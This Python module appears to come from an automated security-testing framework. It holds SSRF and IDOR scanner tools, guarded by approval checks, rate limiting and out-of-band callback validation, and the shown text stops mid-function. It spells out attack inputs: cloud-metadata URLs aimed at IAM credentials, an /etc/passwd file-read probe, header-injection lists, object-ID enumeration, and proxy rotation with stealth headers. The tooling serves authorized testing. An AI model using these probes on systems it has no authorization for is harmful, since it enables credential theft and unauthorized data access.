import hashlib
import json
import re
import time
from typing import Any, Optional
from urllib.parse import urlparse, urljoin, urlencode, parse_qs, urlunparse
from core.proxy_router import proxy_router
from core.tool_transport import guarded_requests as requests
import urllib3
from core.tool_decorator import crewai_tool as tool
from core.cancellation import check_cancelled
from core.checkpoint import require_approval
from core.rate_limiter import rate_limiter
from core.redact import redact
from core.auth_store import inject_into_session
from engines.oob_engine import oob_engine
from engines.stealth_engine import stealth_get, stealth
from core.structured_contract import ObservationV1, CandidateFindingV1, ToolErrorV1, ToolResultV1

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ── Shared session ────────────────────────────────────────────────────────────
HEADERS = {
    "User-Agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36"
}

def _domain_of(url: str) -> str:
    try:
        return urlparse(url).netloc.split(":")[0].lower()
    except Exception:
        return url

def _validate_params_exist(url: str, params: list, logger=None, session=None) -> list:
    """
    Validasi parameter mana that benar-benar received endpoint.
    Kirim benign value (angka 1) ke setiap parameter.
    Parameter that bikin response beda from baseline = ada, sisanya skip.
    """
    tool_name = "SSRF Param Validator"
    valid_params = []

    client = session or SESSION
    try:
        # Capture baseline
        baseline_resp = client.get(url, timeout=5, allow_redirects=False)
        baseline_body = baseline_resp.text
        baseline_status = baseline_resp.status_code
    except Exception:
        # Kalau baseline gagal, return all parameter (fallback)
        return params

    for param in params:
        try:
            test_url = f"{url}{'&' if '?' in url else '?'}{param}=1"
            rate_limiter.wait(_domain_of(url))
            resp = client.get(test_url, timeout=5, allow_redirects=False)

            # Parameter dianggap ada kalau:
            # 1. Status code berubah (misal 400 → 200), atau
            # 2. Body length berubah signifikan (>50 bytes), atau
            # 3. Body content berubah (bukan cuma timestamp)
            status_changed = resp.status_code != baseline_status
            length_diff = abs(len(resp.text) - len(baseline_body))
            body_changed = resp.text != baseline_body

            if status_changed or length_diff > 50 or body_changed:
                valid_params.append(param)
        except Exception:
            continue

    if logger and valid_params:
        logger.add_log(tool_name, "INFO", f"Valid params found: {valid_params}")
    elif logger:
        logger.add_log(tool_name, "INFO", "No valid params found — skipping parameter-based SSRF")

    return valid_params

def _logger():
    try:
        from tools.custom_tools import exec_logger
        return exec_logger
    except Exception:
        return None


def _session_metrics(url: str) -> tuple[dict, object]:
    """Resolve session identity metadata without copying credential values."""
    from core.session_rules import attach_session_to_kwargs

    try:
        from core.identity_context import get_execution_context

        context = get_execution_context()
    except Exception:
        context = None
    raw = {
        "session_id": getattr(context, "session_id", "") if context else "",
        "identity_id": getattr(context, "identity_id", "") if context else "",
        "auth_context_id": getattr(context, "auth_context_id", "") if context else "",
        "header_names": list(HEADERS.keys()),
    }
    _, directive = attach_session_to_kwargs(_domain_of(url), raw)
    projection = directive.to_dict()
    return {
        "session": projection,
        "session_action": directive.action,
        "interaction_log": [{
            "type": "session_attach",
            "action": directive.action,
            "domain": directive.domain,
            "reason": directive.reason,
            "session_id": directive.session_id,
            "identity_id": directive.identity_id,
            "auth_context_id": directive.auth_context_id,
            "header_names": list(directive.header_names),
            "cookie_names": list(directive.cookie_names),
        }],
    }, directive


def _session_blocked_result(tool_name: str, url: str, metrics: dict, directive: object) -> ToolResultV1:
    action = str(getattr(directive, "action", "require_refresh"))
    code = "session_expired" if action == "block_expired" else "session_refresh_required"
    message = (
        "The selected session is expired or revoked."
        if code == "session_expired"
        else "The selected session requires an explicit identity and auth context."
    )
    return ToolResultV1(
        tool_name=tool_name,
        category="recon",
        target=url,
        status="failed",
        summary=f"{tool_name} did not run because its session directive is not usable.",
        metrics=metrics,
        errors=[ToolErrorV1(code=code, message=message, retryable=False)],
    )


def _proxy_kwargs(proxy: Optional[dict]) -> dict:
    """Do not pass ``proxies=None`` and accidentally use ambient proxies."""
    return {"proxies": proxy} if proxy else {}


def _safe_target(url: str) -> str:
    """Keep endpoint identity while removing query values from durable output."""
    try:
        parsed = urlparse(str(url or ""))
        names = []
        for name in parse_qs(parsed.query, keep_blank_values=True):
            if name and name not in names:
                names.append(name)
        return urlunparse((parsed.scheme, parsed.netloc, parsed.path or "/", "", urlencode([(name, "") for name in names]), ""))
    except (TypeError, ValueError):
        return redact(str(url or ""))[:4000]


def _oob_projection(oob_result: Any) -> dict[str, Any]:
    """Project an OOB response to a bounded, value-free ledger."""
    def _integer(value: Any) -> int:
        try:
            return max(0, int(value or 0))
        except (TypeError, ValueError):
            return 0

    def _number(value: Any) -> float:
        try:
            return round(float(value or 0), 2)
        except (TypeError, ValueError):
            return 0.0

    data = oob_result if isinstance(oob_result, dict) else {}
    ledger = data.get("oob_ledger") if isinstance(data.get("oob_ledger"), dict) else {}
    correlation_id = str(data.get("correlation_id") or ledger.get("correlation_id") or "")[:200]
    correlation_status = str(
        data.get("correlation_status") or ledger.get("status") or "missing"
    ).lower()
    if correlation_status not in {"correlated", "missing", "stale", "ambiguous"}:
        correlation_status = "missing"
    interaction_digests = [
        str(item)[:128]
        for item in (ledger.get("interaction_digests") or data.get("interaction_digests") or [])
        if str(item).strip()
    ][:50]
    protocols = [
        str(item)[:40].lower()
        for item in (ledger.get("protocols_seen") or data.get("protocols_seen") or [])
        if str(item).strip()
    ][:20]
    return {
        "correlation_id": correlation_id,
        "correlation_status": correlation_status,
        "target_attributed": bool(data.get("target_attributed") or ledger.get("target_attributed")),
        "stale_callback": bool(data.get("stale_callback") or ledger.get("stale_callback")),
        "interaction_digests": interaction_digests,
        "protocols_seen": list(dict.fromkeys(protocols)),
        "injection_attempts": _integer(data.get("injection_attempts") or ledger.get("injection_attempts")),
        "poll_duration": _number(data.get("poll_duration") or ledger.get("poll_duration")),
        "control_correlation_id": str(data.get("control_correlation_id") or ledger.get("control_correlation_id") or "")[:200],
        "control_status": str(data.get("control_status") or ledger.get("control_status") or "not_checked"),
        "control_without_callback": bool(data.get("control_without_callback") or ledger.get("control_without_callback")),
        "reproduction_correlation_id": str(data.get("reproduction_correlation_id") or ledger.get("reproduction_correlation_id") or "")[:200],
        "reproduction_status": str(data.get("reproduction_status") or ledger.get("reproduction_status") or "not_checked"),
        "reproduction_target_attributed": bool(data.get("reproduction_target_attributed") or ledger.get("reproduction_target_attributed")),
        "reproduction_stale_callback": bool(data.get("reproduction_stale_callback") or ledger.get("reproduction_stale_callback")),
    }


def _oob_is_reproducible(ledger: dict[str, Any]) -> bool:
    """Only the complete fresh/control/attributed OOB proof may create a candidate."""
    return bool(
        ledger.get("correlation_status") == "correlated"
        and ledger.get("target_attributed")
        and not ledger.get("stale_callback")
        and ledger.get("control_status") == "clean"
        and ledger.get("control_without_callback")
        and ledger.get("reproduction_status") == "fresh"
        and ledger.get("reproduction_target_attributed")
        and not ledger.get("reproduction_stale_callback")
    )


def _oob_validation_evidence(oob_result: dict, target_url: str) -> list[dict]:
    """Project OOB results into typed evidence without inventing proof.

    The adapter may establish a fresh callback, but it does not automatically
    establish a clean reproduction or a no-callback control.  Missing roles
    are intentionally omitted so the V2 validator remains inconclusive rather
    than treating a boolean ``oob_verified`` flag as validation.
    """
    if not isinstance(oob_result, dict):
        return []
    ledger = oob_result.get("oob_ledger") if isinstance(oob_result.get("oob_ledger"), dict) else {}
    correlation_id = str(
        oob_result.get("correlation_id") or ledger.get("correlation_id") or ""
    )
    if not correlation_id:
        return []
    common = {
        "correlation_id": correlation_id,
        "correlation_status": str(oob_result.get("correlation_status") or ledger.get("status") or "missing"),
        "target_attributed": bool(oob_result.get("target_attributed") or ledger.get("target_attributed")),
        "stale_callback": bool(oob_result.get("stale_callback") or ledger.get("stale_callback")),
        "injection_attempts": int(oob_result.get("injection_attempts") or ledger.get("injection_attempts") or 0),
        "interaction_digests": list(ledger.get("interaction_digests") or []),
        "control_status": str(oob_result.get("control_status") or "not_checked"),
        "control_without_callback": bool(oob_result.get("control_without_callback", False)),
        "reproduction_status": str(oob_result.get("reproduction_status") or "not_checked"),
    }
    rows = [
        {
            "role": "test",
            "kind": "http_exchange",
            "target_url": target_url,
            "summary": "SSRF canary injection attempt recorded.",
            "metadata": {**common, "oob_role": "injection"},
        },
        {
            "role": "oob",
            "kind": "oob_correlation",
            "target_url": target_url,
            "summary": "OOB correlation result recorded.",
            "metadata": {**common, "oob_role": "callback"},
        },
    ]
    if common["control_without_callback"]:
        rows.append({
            "role": "negative_control",
            "kind": "oob_correlation",
            "target_url": target_url,
            "summary": "OOB negative control completed without a callback.",
            "metadata": {**common, "oob_role": "negative_control", "control_without_callback": True},
        })
    if common["reproduction_status"] == "fresh":
        rows.append({
            "role": "reproduction",
            "kind": "oob_correlation",
            "target_url": target_url,
            "summary": "Fresh OOB reproduction recorded.",
            "metadata": {**common, "oob_role": "reproduction", "reproduced": True},
        })
    return rows


def _poll_scan_canary(canary_domain: str, target_url: str) -> dict:
    """Poll one scan canary through the typed OOB adapter.

    The previous implementation called a non-existent ``poll_interactions``
    method and swallowed the resulting ``AttributeError``.  Keep this legacy
    parameter/header path useful for triage, but expose only the typed poll
    metadata; the full OOB validator still requires control and reproduction.
    """
    host = _domain_of(f"http://{canary_domain}")
    correlation_id = host.split(".", 1)[0].strip()
    if not correlation_id or "-" not in correlation_id:
        return {}
    try:
        return oob_engine.poll_logs(
            correlation_id,
            timeout=3,
            interval=1,
            vuln_type="ssrf",
            injection_attempts=1,
        )
    except Exception:
        return {}


# ═══════════════════════════════════════════════════════════════════════════════
# SSRF SCANNER
# ═══════════════════════════════════════════════════════════════════════════════

# Cloud metadata endpoints that sering jadi target SSRF
CLOUD_METADATA_URLS = [
    "http://169.254.169.254/latest/meta-data/",           # AWS IMDSv1
    "http://169.254.169.254/latest/meta-data/iam/",       # AWS IAM role
    "http://metadata.google.internal/computeMetadata/v1/",# GCP
    "http://169.254.169.254/metadata/v1/",                # DigitalOcean
    "http://100.100.100.200/latest/meta-data/",           # Alibaba Cloud
]

# Parameter names that sering dipake for SSRF
SSRF_PARAMS = [
    "url", "uri", "link", "src", "source", "href",
    "path", "dest", "destination", "redirect", "proxy",
    "fetch", "load", "file", "document", "page",
    "callback", "host", "site", "data", "feed",
    "image", "img", "picture", "pdf", "resource",
    "endpoint", "api", "service", "webhook",
]

# Header injection points for SSRF
SSRF_HEADERS = [
    "X-Forwarded-For",
    "X-Forwarded-Host",
    "X-Real-IP",
    "X-Custom-IP-Authorization",
    "X-Originating-IP",
    "Host",
    "X-Remote-IP",
    "X-Client-IP",
]


@tool
def scan_ssrf(url: str, canary_domain: str = "") -> ToolResultV1:
    """
    Test target for Server-Side Request Forgery (SSRF) vulnerability with proteksi rotasi proxy.
    """
    logger = _logger()
    tool_name = "SSRF Scanner"

    if check_cancelled(logger):
        return ToolResultV1(
            tool_name="scan_ssrf",
            category="recon",
            target=url,
            status="cancelled",
            summary="SSRF scan cancelled by the active job.",
            errors=[ToolErrorV1(code="cancelled", message="job cancelled by user", retryable=True)],
        )

    approved = require_approval(
        action=f"SSRF scan on {url}",
        context=f"Test {len(SSRF_PARAMS)} parameter + cloud metadata endpoints + header injection",
        risk="medium",
        exec_logger=logger,
    )
    if not approved:
        return ToolResultV1(
            tool_name="scan_ssrf",
            category="recon",
            target=url,
            status="cancelled",
            summary="SSRF scan cancelled: approval rejected or timed out.",
            errors=[ToolErrorV1(code="approval_rejected", message="approval rejected or timed out")],
        )

    session_metrics, directive = _session_metrics(url)
    if getattr(directive, "action", "") in {"block_expired", "require_refresh"}:
        return _session_blocked_result("scan_ssrf", url, session_metrics, directive)

    # Never share a cookie jar between identities/jobs.
    SESSION = requests.Session()
    SESSION.verify = True

    # Use OOB engine canary if not provided
    if not canary_domain:
        from engines.oob_engine import oob_engine
        canary_domain = oob_engine.generate_subdomain("ssrf")

    domain = _domain_of(url)
    findings = []
    tested = 0

    # Inject auth session jika ada
    try:
        from core.identity_context import get_execution_context

        context = get_execution_context()
    except Exception:
        context = None
    inject_into_session(
        SESSION,
        domain,
        session_id=getattr(context, "session_id", "") if context else "",
        identity_id=getattr(context, "identity_id", "") if context else "",
        auth_context_id=getattr(context, "auth_context_id", "") if context else "",
    )

    if logger:
        logger.add_log(tool_name, "PROCESSING", "Phase 1: Parameter-based SSRF test")

    # Validasi parameter senot yet test — skip param that gak ada di endpoint
    valid_params = _validate_params_exist(url, SSRF_PARAMS, logger, SESSION)
    if not valid_params:
        if logger:
            logger.add_log(tool_name, "INFO", "No valid SSRF params found — skipping Phase 1")
        valid_params = []  # Skip phase 1

    ssrf_payloads = [
        f"http://{canary_domain}/ssrf-test",
        f"https://{canary_domain}/ssrf-test",
    ] + CLOUD_METADATA_URLS

    for param in valid_params:
        if check_cancelled(logger):
            break

        for payload in ssrf_payloads[:3]:
            test_url = f"{url}{'&' if '?' in url else '?'}{param}={payload}"
            rate_limiter.wait(domain)

            # [SUNTIK PROXY] Ambil proxy acak khusus for request ini
            current_proxy = proxy_router.get_proxy()

            try:
                t_start = time.time()
                # Use stealth request with browser-like headers
                stealth_headers = stealth.get_browser_headers(test_url)
                resp = SESSION.get(test_url, headers=stealth_headers, allow_redirects=False, **_proxy_kwargs(current_proxy), timeout=4)
                t_elapsed = time.time() - t_start
                tested += 1

                body = resp.text[:2000]

                # ── OOB VERIFICATION MANDATORY ─────────────────────────────
                # Jangan flag SSRF cuma based on HTTP response.
                # Harus ada callback ke OOB server dulu.
                oob_verified = False
                oob_evidence = ""

                # Poll through the typed OOB adapter.  A callback remains a
                # candidate signal until the mandatory control/reproduction
                # run in ``test_blind_ssrf`` is complete.
                oob_result = _poll_scan_canary(canary_domain, test_url)
                if oob_result.get("found"):
                    oob_verified = True
                    oob_evidence = "Fresh OOB callback observed for this scan canary."

                if oob_verified:
                    findings.append({
                        "type": "SSRF",
                        "severity": "HIGH",
                        "parameter": param,
                        "payload": payload,
                        "test_url": test_url,
                        "evidence": oob_evidence,
                        "response_preview": redact(body[:300]),
                        "oob_verified": True,
                        "correlation_status": oob_result.get("correlation_status", "missing"),
                        "target_attributed": bool(oob_result.get("target_attributed")),
                        "stale_callback": bool(oob_result.get("stale_callback")),
                        "validation_evidence": _oob_validation_evidence(oob_result, test_url),
                        "validation_required": True,
                    })
                    if logger:
                        logger.add_log(tool_name, "WARNING", f"OOB SSRF candidate via parameter: {param}")
                else:
                    # No OOB callback = kemungkinan FP, jangan flag
                    if logger:
                        logger.add_log(
                        tool_name, "INFO",
                        f"SSRF test {param} — no OOB callback, skipping (potential FP)"
                        )

            except (requests.exceptions.ProxyError, requests.exceptions.Timeout):
                # Bersihkan proxy sampah from pool memori jika RTO/Error
                if current_proxy:
                    proxy_router.remove_dead_proxy(current_proxy)
                continue
            except requests.exceptions.ConnectionError:
                continue
            except Exception as e:
                if logger:
                    logger.add_log(tool_name, "WARNING", f"Error test {param}: {str(e)[:100]}")
                continue

    if logger:
        logger.add_log(tool_name, "PROCESSING", "Phase 2: Header-based SSRF test")

    if not check_cancelled(logger):
        for header in SSRF_HEADERS:
            rate_limiter.wait(domain)
            current_proxy = proxy_router.get_proxy()
            try:
                test_headers = {**HEADERS, header: f"http://{canary_domain}/header-ssrf"}
                resp = SESSION.get(url, headers=test_headers, allow_redirects=False, **_proxy_kwargs(current_proxy), timeout=4)
                body = resp.text[:1000]

                # The callback itself is only an observation.  Promotion is
                # deferred to the typed OOB control/reproduction validator.
                oob_result = _poll_scan_canary(canary_domain, url)
                oob_verified = bool(oob_result.get("found"))
                oob_evidence = f"Fresh OOB callback observed for header {header}."

                if oob_verified:
                    findings.append({
                        "type": "SSRF via Header",
                        "severity": "HIGH",
                        "header": header,
                        "payload": f"http://{canary_domain}",
                        "evidence": oob_evidence,
                        "oob_verified": True,
                        "correlation_status": oob_result.get("correlation_status", "missing"),
                        "target_attributed": bool(oob_result.get("target_attributed")),
                        "stale_callback": bool(oob_result.get("stale_callback")),
                        "validation_evidence": _oob_validation_evidence(oob_result, url),
                        "validation_required": True,
                    })
                    if logger:
                        logger.add_log(tool_name, "WARNING", f"OOB SSRF candidate via header: {header}")
                else:
                    if logger:
                        logger.add_log(
                        tool_name, "INFO",
                        f"Header SSRF test {header} — no OOB callback, skipping"
                        )
                tested += 1
            except (requests.exceptions.ProxyError, requests.exceptions.Timeout):
                if current_proxy:
                    proxy_router.remove_dead_proxy(current_proxy)
                continue
            except Exception:
                pass

    if logger:
        logger.add_log(tool_name, "PROCESSING", "Phase 3: Direct metadata endpoint test")

    if not check_cancelled(logger):
        parsed = urlparse(url)
        base = f"{parsed.scheme}://{parsed.netloc}"
        internal_paths = ["/?url=http://localhost/", "/?url=http://127.0.0.1/", "/?file=///etc/passwd"]
        
        for path in internal_paths:
            if check_cancelled(logger):
                break
            rate_limiter.wait(domain)
            current_proxy = proxy_router.get_proxy()
            try:
                resp = SESSION.get(f"{base}{path}", headers=HEADERS, **_proxy_kwargs(current_proxy), timeout=4)
                body = resp.text[:500]
                if "root:" in body or "localhost" in body.lower():
                    findings.append({
                        "type": "SSRF/LFI Combo",
                        "severity": "HIGH",
                        "path": path,
                        "evidence": "Internal resource exposed via path parameter",
                        "validation_required": True,
                        "correlation_status": "not_applicable",
                    })
                tested += 1
            except (requests.exceptions.ProxyError, requests.exceptions.Timeout):
                if current_proxy:
                    proxy_router.remove_dead_proxy(current_proxy)
                continue
            except Exception:
                pass

    # ── Phase 4: OOB Blind SSRF (Private interactsh server) ───────────────────
    oob_result: dict[str, Any] = {}
    oob_ledger: dict[str, Any] = {}
    oob_error: Optional[ToolErrorV1] = None
    if not check_cancelled(logger):
        if logger:
            logger.add_log(tool_name, "PROCESSING", "Phase 4: OOB Blind SSRF (interactsh)")

        try:
            oob_result = oob_engine.test_blind_ssrf(
                url=url,
                params=",".join(SSRF_PARAMS),
                exec_logger=logger,
            )
            oob_ledger = _oob_projection(oob_result)
        except Exception as e:
            if logger:
                logger.add_log(tool_name, "WARNING", f"OOB SSRF test error: {str(e)[:100]}")
            oob_error = ToolErrorV1(
                code="oob_test_failed",
                message="The typed OOB SSRF harness failed before producing a complete ledger.",
                retryable=True,
                details={"error_type": type(e).__name__},
            )

    signal_observations: list[ObservationV1] = []
    for index, signal in enumerate(findings[:200]):
        signal_type = str(signal.get("type") or "ssrf_signal")[:120]
        signal_target = _safe_target(str(signal.get("test_url") or url))
        signal_observations.append(ObservationV1(
            role="test",
            kind="ssrf_probe",
            summary=f"SSRF probe produced an unvalidated signal: {signal_type}.",
            target_url=signal_target,
            method="GET",
            metadata={
                "protocol": "http",
                "parser_context": "unknown",
                "signal_index": index,
                "signal_type": signal_type,
                "parameter": str(signal.get("parameter") or "")[:200],
                "header": str(signal.get("header") or "")[:200],
                "correlation_status": str(signal.get("correlation_status") or "not_applicable"),
                "target_attributed": bool(signal.get("target_attributed")),
                "stale_callback": bool(signal.get("stale_callback")),
                "semantic_result": "candidate_only",
                "validation_required": True,
            },
        ))

    oob_observation_ids: list[str] = []
    if oob_ledger:
        for role, kind, summary in (
            ("test", "oob_injection", "OOB SSRF injection ledger recorded."),
            ("oob", "oob_correlation", "OOB SSRF correlation ledger recorded."),
        ):
            observation = ObservationV1(
                role=role,
                kind=kind,
                summary=summary,
                target_url=_safe_target(url),
                method="GET",
                metadata={
                    "protocol": "http",
                    "parser_context": "unknown",
                    "correlation_id": oob_ledger.get("correlation_id", ""),
                    "correlation_status": oob_ledger.get("correlation_status", "missing"),
                    "target_attributed": oob_ledger.get("target_attributed", False),
                    "stale_callback": oob_ledger.get("stale_callback", False),
                    "injection_attempts": oob_ledger.get("injection_attempts", 0),
                    "interaction_digests": oob_ledger.get("interaction_digests", []),
                    "control_status": oob_ledger.get("control_status", "not_checked"),
                    "reproduction_status": oob_ledger.get("reproduction_status", "not_checked"),
                    "semantic_result": "candidate_only",
                    "validation_required": True,
                },
            )
            signal_observations.append(observation)
            oob_observation_ids.append(observation.observation_id)
        if oob_ledger.get("control_without_callback"):
            signal_observations.append(ObservationV1(
                role="negative_control",
                kind="oob_correlation",
                summary="OOB negative control completed without a callback.",
                target_url=_safe_target(url),
                method="GET",
                metadata={
                    "protocol": "http",
                    "correlation_id": oob_ledger.get("control_correlation_id", ""),
                    "control_status": oob_ledger.get("control_status", "clean"),
                    "control_without_callback": True,
                },
            ))
        if oob_ledger.get("reproduction_status") == "fresh":
            signal_observations.append(ObservationV1(
                role="reproduction",
                kind="oob_correlation",
                summary="Fresh OOB reproduction completed.",
                target_url=_safe_target(url),
                method="GET",
                metadata={
                    "protocol": "http",
                    "correlation_id": oob_ledger.get("reproduction_correlation_id", ""),
                    "reproduction_status": "fresh",
                    "target_attributed": oob_ledger.get("reproduction_target_attributed", False),
                    "stale_callback": oob_ledger.get("reproduction_stale_callback", False),
                },
            ))

    candidates: list[CandidateFindingV1] = []
    if _oob_is_reproducible(oob_ledger):
        candidates.append(CandidateFindingV1(
            title="Blind SSRF candidate with complete OOB proof roles",
            vuln_type="ssrf",
            severity="HIGH",
            target_url=_safe_target(url),
            method="GET",
            injection_point="oob",
            status="suspected",
            confidence_score=0.8,
            confidence_reasons=["Fresh target-attributed correlation, clean negative control, and fresh reproduction were observed."],
            observation_ids=[*oob_observation_ids],
            metadata={
                "protocol": "http",
                "correlation_id": oob_ledger.get("correlation_id", ""),
                "target_attributed": True,
                "stale_callback": False,
                "control_status": "clean",
                "reproduction_status": "fresh",
                "validation_required": True,
            },
        ).ensure_fingerprint())

    status = "cancelled" if check_cancelled(logger) else "partial" if oob_error else "succeeded"
    metrics = {
        "protocol": "http",
        "parser_context": "unknown",
        "total_tests": tested,
        "signal_count": len(findings),
        "signal_types": sorted({str(item.get("type") or "ssrf_signal")[:120] for item in findings}),
        "session": session_metrics.get("session", {}),
        "session_action": session_metrics.get("session_action", "anonymous"),
        "interaction_log": session_metrics.get("interaction_log", []),
        "oob_ledger": oob_ledger,
        "oob_status": oob_ledger.get("correlation_status", "missing"),
        "oob_injection_attempts": oob_ledger.get("injection_attempts", 0),
        "oob_poll_duration": oob_ledger.get("poll_duration", 0),
        "oob_control_status": oob_ledger.get("control_status", "not_checked"),
        "oob_reproduction_status": oob_ledger.get("reproduction_status", "not_checked"),
        "candidate_count": len(candidates),
    }

    if logger:
        logger.add_log(tool_name, "WARNING" if findings else "SUCCESS", f"SSRF scan selesai. {tested} tests, {len(findings)} findings.")
    return ToolResultV1(
        tool_name="scan_ssrf",
        category="recon",
        target=_safe_target(url),
        status=status,
        inputs_redacted={"url": _safe_target(url), "canary_configured": bool(canary_domain)},
        summary=f"SSRF scan completed with {tested} probes and {len(findings)} unvalidated signals.",
        observations=signal_observations,
        candidate_findings=candidates,
        metrics=metrics,
        errors=[oob_error] if oob_error else [],
    )


# ═══════════════════════════════════════════════════════════════════════════════
# IDOR SCANNER
# ═══════════════════════════════════════════════════════════════════════════════

# Patterns for deteksi ID di URL
ID_PATTERNS = [
    re.compile(r'/(\d+)(?:/|$|\?)'),           # numeric: /123 atau /123/
    re.compile(r'/([a-f0-9]{8}-[a-f0-9]{4}-[a-f0-9]{4}-[a-f0-9]{4}-[a-f0-9]{12})'),  # UUID
    re.compile(r'[?&](?:id|user_id|account_id|record_id|doc_id|item_id|order_id)=(\w+)'),  # query param
]

# ID values for dicoba (sequential + common test values)
def _generate_test_ids(original_id: str) -> list:
    """Generate ID candidates based on format original."""
    candidates = []

    if original_id.isdigit():
        n = int(original_id)
        # Sequential neighbors
        for delta in [-2, -1, 1, 2, 100, 1000]:
            candidate = n + delta
            if candidate > 0:
                candidates.append(str(candidate))
        # Common admin IDs
        candidates.extend(["1", "2", "0", "999", "9999"])

    elif "-" in original_id and len(original_id) == 36:
        # UUID — test predictable variants
        parts = original_id.split("-")
        # Increment last segment
        try:
            last = int(parts[-1], 16)
            parts[-1] = format(last + 1, "012x")
            candidates.append("-".join(parts))
        except Exception:
            pass
        candidates.append("00000000-0000-0000-0000-000000000001")
        candidates.append("00000000-0000-0000-0000-000000000000")
    else:
        # String ID — test common variants
        candidates = ["1", "admin", "test", "user", "root", "0"]

    return list(dict.fromkeys(candidates))  # dedup, preserve order


@tool
def scan_idor(url: str, cookies: str = "", auth_header: str = "") -> ToolResultV1:
    """
    Test target for Insecure Direct Object Reference (IDOR) vulnerability with proteksi rotasi proxy.
    """
    logger = _logger()
    tool_name = "IDOR Scanner"

    if check_cancelled(logger):
        return ToolResultV1(
            tool_name="scan_idor",
            category="access_control",
            target=url,
            status="cancelled",
            summary="IDOR scan cancelled by the active job.",
            errors=[ToolErrorV1(code="cancelled", message="job cancelled by user", retryable=True)],
        )

    approved = require_approval(
        action=f"IDOR scan on {url}",
        context=f"Enumerate resource IDs dan test access control. Cookies: {'ada' if cookies else 'not ada'}",
        risk="medium",
        exec_logger=logger,
    )
    if not approved:
        return ToolResultV1(
            tool_name="scan_idor",
            category="access_control",
            target=url,
            status="cancelled",
            summary="IDOR scan cancelled: approval rejected or timed out.",
            errors=[ToolErrorV1(code="approval_rejected", message="approval rejected or timed out")],
        )

    session_metrics, directive = _session_metrics(url)
    if getattr(directive, "action", "") in {"block_expired", "require_refresh"}:
        return _session_blocked_result(tool_name, url, session_metrics, directive)

    SESSION = requests.Session()
    SESSION.verify = True

    domain = _domain_of(url)
    findings = []
    all_tests = []
    request_failures = 0

    try:
        from core.identity_context import get_execution_context

        context = get_execution_context()
    except Exception:
        context = None
    inject_into_session(
        SESSION,
        domain,
        session_id=getattr(context, "session_id", "") if context else "",
        identity_id=getattr(context, "identity_id", "") if context else "",
        auth_context_id=getattr(context, "auth_context_id", "") if context else "",
    )

    test_headers = {**HEADERS}
    if cookies:
        test_headers["Cookie"] = cookies
    if auth_header:
        test_headers["Authorization"] = auth_header

    extracted_ids = []
    for pattern in ID_PATTERNS:
        matches = pattern.findall(url)
        for match in matches:
            extracted_ids.append({
                "original": match,
                "location": "url" if "?" not in url.split(match)[0] else "query",
                "pattern": pattern.pattern,
            })

    if not extracted_ids:
        observation = ObservationV1(
            role="external",
            kind="idor_surface",
            summary="No object identifier was found in the supplied locator.",
            target_url=_safe_target(url),
            method="GET",
            metadata={
                "protocol": "http",
                "parser_context": "unknown",
                "observation_only": True,
                "id_count": 0,
            },
        )
        return ToolResultV1(
            tool_name="scan_idor",
            category="access_control",
            target=_safe_target(url),
            status="succeeded",
            inputs_redacted={
                "url": _safe_target(url),
                "cookies_supplied": bool(cookies),
                "auth_header_supplied": bool(auth_header),
            },
            summary="No object identifier was found; no IDOR replay was attempted.",
            observations=[observation],
            metrics={
                "protocol": "http",
                "parser_context": "unknown",
                "observation_only": True,
                "candidate_count": 0,
                **session_metrics,
            },
        )

    if logger:
        logger.add_log(tool_name, "PROCESSING", f"Found {len(extracted_ids)} ID di URL: {[i['original'] for i in extracted_ids]}")

    # Baseline Request with Proxy
    rate_limiter.wait(domain)
    current_proxy = proxy_router.get_proxy()
    try:
        baseline = SESSION.get(url, headers=test_headers, allow_redirects=True, **_proxy_kwargs(current_proxy), timeout=5)
        baseline_status = baseline.status_code
        baseline_length = len(baseline.text)
        baseline_body = baseline.text[:500]
    except (requests.exceptions.ProxyError, requests.exceptions.Timeout):
        if current_proxy:
            proxy_router.remove_dead_proxy(current_proxy)
        return ToolResultV1(
            tool_name="scan_idor",
            category="access_control",
            target=_safe_target(url),
            status="failed",
            summary="IDOR scanner could not establish its baseline request.",
            metrics={"protocol": "http", "baseline_request_failed": True, **session_metrics},
            errors=[ToolErrorV1(code="baseline_request_failed", message="baseline request failed because of proxy or timeout", retryable=True)],
        )
    except Exception as e:
        return ToolResultV1(
            tool_name="scan_idor",
            category="access_control",
            target=_safe_target(url),
            status="failed",
            summary="IDOR scanner could not establish its baseline request.",
            metrics={"protocol": "http", "baseline_request_failed": True, **session_metrics},
            errors=[ToolErrorV1(code="baseline_request_failed", message="baseline request failed", retryable=True, details={"error_type": type(e).__name__})],
        )

    # Fuzzing Variant ID with Proxy
    for id_info in extracted_ids:
        original_id = id_info["original"]
        test_ids = _generate_test_ids(original_id)

        if logger:
            logger.add_log(tool_name, "PROCESSING", f"Testing ID '{original_id}' with {len(test_ids)} variants")

        for test_id in test_ids[:8]:
            if check_cancelled(logger):
                break

            test_url = url.replace(original_id, test_id, 1)
            if test_url == url:
                continue

            rate_limiter.wait(domain)
            current_proxy = proxy_router.get_proxy()
            try:
                resp = SESSION.get(test_url, headers=test_headers, allow_redirects=True, **_proxy_kwargs(current_proxy), timeout=4)
                resp_length = len(resp.text)
                resp_body = resp.text[:500]

                test_result = {
                    "original_id": original_id,
                    "test_id": test_id,
                    "test_url": test_url,
                    "status_code": resp.status_code,
                    "response_length": resp_length,
                }

                is_interesting = False
                evidence = []

                if resp.status_code == 200 and baseline_status == 200:
                    length_diff = abs(resp_length - baseline_length)
                    if length_diff > 50 and resp_length > 100:
                        is_interesting = True
                        evidence.append(f"Response length berbeda: {baseline_length} vs {resp_length}")

                    pii_patterns = [r'\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Z|a-z]{2,}\b', r'"(?:email|phone|address|ssn|dob|name|username)":\s*"[^"]{3,}"']
                    for pii_pattern in pii_patterns:
                        if re.search(pii_pattern, resp_body, re.I) and not re.search(pii_pattern, baseline_body, re.I):
                            is_interesting = True
                            evidence.append("PII pattern detected di response that not found di baseline")
                            break

                if baseline_status == 403 and resp.status_code == 200:
                    is_interesting = True
                    evidence.append("Access control bypass: 403 → 200 sealready ID manipulation")

                if baseline_status == 401 and resp.status_code == 200:
                    is_interesting = True
                    evidence.append("Auth bypass: 401 → 200 sealready ID manipulation")

                if is_interesting:
                    findings.append({
                        "type": "IDOR",
                        "severity": "HIGH" if any("bypass" in e for e in evidence) else "MEDIUM",
                        "original_id": original_id,
                        "accessible_id": test_id,
                        "test_url": test_url,
                        "baseline_status": baseline_status,
                        "found_status": resp.status_code,
                        "evidence": evidence,
                        "response_preview": redact(resp_body[:300]),
                    })

